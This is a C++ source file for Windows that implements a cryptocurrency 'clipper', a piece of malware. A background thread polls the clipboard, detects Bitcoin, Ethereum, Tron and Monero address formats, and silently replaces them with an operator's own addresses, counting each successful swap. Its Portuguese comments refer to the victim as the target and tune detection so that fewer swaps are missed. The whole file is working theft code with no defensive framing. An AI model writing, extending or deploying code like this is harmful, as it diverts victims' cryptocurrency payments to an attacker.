// language: C++, file: clipper.cpp
#include "clipper.h"

#include <windows.h>

#include <atomic>
#include <cctype>
#include <cstring>
#include <map>
#include <mutex>
#include <string>
#include <thread>

namespace {

std::atomic<bool> g_running{false};
std::atomic<unsigned long long> g_swaps{0};
std::thread g_worker;
std::mutex g_map_mutex;
std::map<std::string, std::wstring> g_targets;   // moeda -> endereco do operador
std::wstring g_last_seen;                        // ultimo texto que ja vimos

std::wstring widen(const std::string& text) {
    if (text.empty()) return std::wstring();
    const int need = MultiByteToWideChar(CP_UTF8, 0, text.data(),
                                         static_cast<int>(text.size()), nullptr, 0);
    if (need <= 0) return std::wstring();
    std::wstring out(static_cast<size_t>(need), L'\0');
    MultiByteToWideChar(CP_UTF8, 0, text.data(), static_cast<int>(text.size()),
                        out.data(), need);
    return out;
}

std::string narrow(const std::wstring& text) {
    if (text.empty()) return std::string();
    const int need = WideCharToMultiByte(CP_UTF8, 0, text.data(),
                                         static_cast<int>(text.size()), nullptr, 0,
                                         nullptr, nullptr);
    if (need <= 0) return std::string();
    std::string out(static_cast<size_t>(need), '\0');
    WideCharToMultiByte(CP_UTF8, 0, text.data(), static_cast<int>(text.size()),
                        out.data(), need, nullptr, nullptr);
    return out;
}

bool base58(wchar_t ch) {
    const wchar_t* alphabet =
        L"123456789ABCDEFGHJKLMNPQRSTUVWXYZabcdefghijkmnopqrstuvwxyz";
    for (const wchar_t* p = alphabet; *p; ++p) {
        if (*p == ch) return true;
    }
    return false;
}

bool is_hex(wchar_t ch) {
    return (ch >= L'0' && ch <= L'9') || (ch >= L'a' && ch <= L'f') ||
           (ch >= L'A' && ch <= L'F');
}

// Reconhece o formato, nao valida checksum: o alvo cola endereco valido de
// qualquer jeito, e validar checksum aqui so faz perder troca.
std::string classify(const std::string& text) {
    if (text.size() < 26 || text.size() > 106) return std::string();
    const std::wstring wide = widen(text);
    if (wide.empty()) return std::string();
    for (const wchar_t ch : wide) {
        if (ch == L' ' || ch == L'\n' || ch == L'\r' || ch == L'\t') return std::string();
    }

    // ETH / BSC / Polygon: 0x + 40 hex
    if (wide.size() == 42 && wide[0] == L'0' && (wide[1] == L'x' || wide[1] == L'X')) {
        for (size_t i = 2; i < wide.size(); ++i) {
            if (!is_hex(wide[i])) return std::string();
        }
        return "eth";
    }
    // TRX: T + 33 base58
    if (wide.size() == 34 && wide[0] == L'T') {
        for (size_t i = 1; i < wide.size(); ++i) {
            if (!base58(wide[i])) return std::string();
        }
        return "trx";
    }
    // BTC: 1/3 + 25..34, ou bc1 + 39..
    if ((wide[0] == L'1' || wide[0] == L'3') && wide.size() >= 26 && wide.size() <= 35) {
        bool ok = true;
        for (const wchar_t ch : wide) {
            if (!base58(ch)) { ok = false; break; }
        }
        if (ok) return "btc";
    }
    if (wide.size() >= 42 && wide.size() <= 62 && wide[0] == L'b' && wide[1] == L'c' &&
        wide[2] == L'1') {
        bool ok = true;
        for (const wchar_t ch : wide) {
            if (!base58(ch) && ch != L'1') { ok = false; break; }
        }
        if (ok) return "btc";
    }
    // XMR: 4/8 + 94 base58 (integrado 106)
    if ((wide[0] == L'4' || wide[0] == L'8') && wide.size() >= 95 && wide.size() <= 106) {
        bool ok = true;
        for (const wchar_t ch : wide) {
            if (!base58(ch)) { ok = false; break; }
        }
        if (ok) return "xmr";
    }
    return std::string();
}

bool read_clipboard(std::wstring& out) {
    if (!OpenClipboard(nullptr)) return false;
    bool ok = false;
    if (HANDLE handle = GetClipboardData(CF_UNICODETEXT)) {
        if (const wchar_t* text = static_cast<const wchar_t*>(GlobalLock(handle))) {
            out.assign(text);
            GlobalUnlock(handle);
            ok = true;
        }
    }
    CloseClipboard();
    return ok;
}

bool write_clipboard(const std::wstring& text) {
    if (!OpenClipboard(nullptr)) return false;
    EmptyClipboard();
    const size_t bytes = (text.size() + 1) * sizeof(wchar_t);
    HGLOBAL handle = GlobalAlloc(GMEM_MOVEABLE, bytes);
    if (!handle) {
        CloseClipboard();
        return false;
    }
    if (void* target = GlobalLock(handle)) {
        std::memcpy(target, text.c_str(), bytes);
        GlobalUnlock(handle);
    }
    const bool ok = SetClipboardData(CF_UNICODETEXT, handle) != nullptr;
    if (!ok) GlobalFree(handle);
    CloseClipboard();
    return ok;
}

void worker() {
    // sem janela: o clipboard retorna vazio para processo sem fila de mensagem
    // em algumas sessoes, por isso a leitura e tolerante a falha
    while (g_running.load()) {
        std::wstring current;
        if (read_clipboard(current) && !current.empty() && current != g_last_seen) {
            const std::string coin = classify(narrow(current));
            if (!coin.empty()) {
                std::wstring replacement;
                {
                    std::lock_guard<std::mutex> lock(g_map_mutex);
                    const auto found = g_targets.find(coin);
                    if (found != g_targets.end()) replacement = found->second;
                }
                if (!replacement.empty() && replacement != current &&
                    write_clipboard(replacement)) {
                    ++g_swaps;
                    g_last_seen = replacement;
                }
            }
        }
        Sleep(400);
    }
}

}  // namespace

namespace clipper {

void start(const std::string& addresses) {
    {
        std::lock_guard<std::mutex> lock(g_map_mutex);
        g_targets.clear();
        size_t begin = 0;
        while (begin < addresses.size()) {
            const size_t comma = addresses.find(',', begin);
            const std::string entry = addresses.substr(
                begin, comma == std::string::npos ? std::string::npos : comma - begin);
            const size_t colon = entry.find(':');
            if (colon != std::string::npos && colon > 0) {
                const std::string coin = entry.substr(0, colon);
                const std::string address = entry.substr(colon + 1);
                if (!address.empty()) g_targets[coin] = widen(address);
            }
            if (comma == std::string::npos) break;
            begin = comma + 1;
        }
    }
    if (g_running.exchange(true)) return;
    g_last_seen.clear();
    g_worker = std::thread(worker);
}

void stop() {
    if (!g_running.exchange(false)) return;
    if (g_worker.joinable()) g_worker.join();
}

bool active() { return g_running.load(); }

unsigned long long swaps() { return g_swaps.load(); }

}  // namespace clipper
